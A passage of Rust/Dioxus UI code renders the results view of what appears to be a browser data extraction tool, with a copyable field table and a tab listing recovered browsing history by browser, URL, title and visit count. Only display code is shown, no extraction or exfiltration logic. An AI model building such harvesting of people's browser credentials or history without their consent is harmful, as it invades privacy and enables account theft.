                                                style: "color: var(--accent); font-weight: 500; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                "{field.name}"
                                            }

                                            // Value
                                            div {
                                                style: "color: var(--text); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                "{field.value}"
                                            }

                                            // Actions
                                            div {
                                                style: "display: flex; justify-content: flex-end;",
                                                button {
                                                    class: "copy-btn",
                                                    style: "background: none; border: none; padding: 4px 8px; color: var(--text-muted); display: inline-flex; align-items: center; border-radius: 4px; hover:background: rgba(255,255,255,0.04);",
                                                    onclick: {
                                                        let val_str = field.value.clone();
                                                        move |_| handle_copy(val_str.clone(), idx + 300000, "auto_val")
                                                    },
                                                    if copied_field() == Some((idx + 300000, "auto_val")) {
                                                        span { style: "color: #34d399;", Check { size: 14 } }
                                                    } else {
                                                        span { Clipboard { size: 14 } }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                })
                            }
                        }
                    }
                } else if active_tab() == "history" {
                    // Headings History
                    div {
                        class: "premium-table-header",
                        style: "display: grid; grid-template-columns: 120px 3fr 2fr 80px; padding: 0.75rem 1rem;",
                        span { "Browser" }
                        span { "URL" }
                        span { "Title" }
                        span { style: "text-align: right;", "Visits" }
                    }

                    // Scrollable Content area
                    div {
                        style: "flex: 1; overflow-y: auto;",
                        if filtered_history.is_empty() {
                            div {
                                style: "display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100%; gap: 10px; color: var(--text-muted); padding: 3rem;",
                                span {
                                    class: if is_loading() { "animate-pulse" } else { "" },
                                    style: "color: var(--accent); background: var(--accent-glow); padding: 12px; border-radius: 50%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--border);",
                                    Clock { size: 24 }
                                }
                                if is_loading() {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "Scan is active. Extracting browsing history..." }
                                } else {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "No history recovered yet" }
                                }
                            }
                        } else {
                            {
                                filtered_history.iter().map(|(idx, hist)| {
                                    let idx = *idx;

                                    rsx! {
                                        div {
                                            key: "hist-{idx}",
                                            class: "credential-row",
                                            style: "display: grid; grid-template-columns: 120px 3fr 2fr 80px; padding: 0.75rem 1rem; align-items: center; font-size: 0.82rem;",
                                            
                                            // Browser
                                            div {
                                                style: "display: flex; align-items: center; gap: 8px; font-weight: 600; color: var(--text);",
                                                span { style: "opacity: 0.8;", {BrowserIcon(&hist.browser)} }
                                                span { "{hist.browser}" }
                                            }

                                            // URL
                                            div {
                                                style: "font-family: monospace; color: var(--accent); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                a {
                                                    href: "{hist.url}",
                                                    target: "_blank",
                                                    style: "text-decoration: none; color: inherit; hover:underline;",
                                                    title: "{hist.url}",
                                                    "{hist.url}"
                                                }
                                            }

                                            // Title
                                            div {
                                                style: "color: var(--text-muted); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                title: "{hist.title}",
                                                "{hist.title}"
                                            }

                                            // Visits
                                            div {
                                                style: "text-align: right; color: var(--text); font-weight: 500;",
                                                "{hist.visits}"
                                            }
                                        }
                                    }
                                })
                            }
                        }
                    }
                }
            }
        }
    }
}
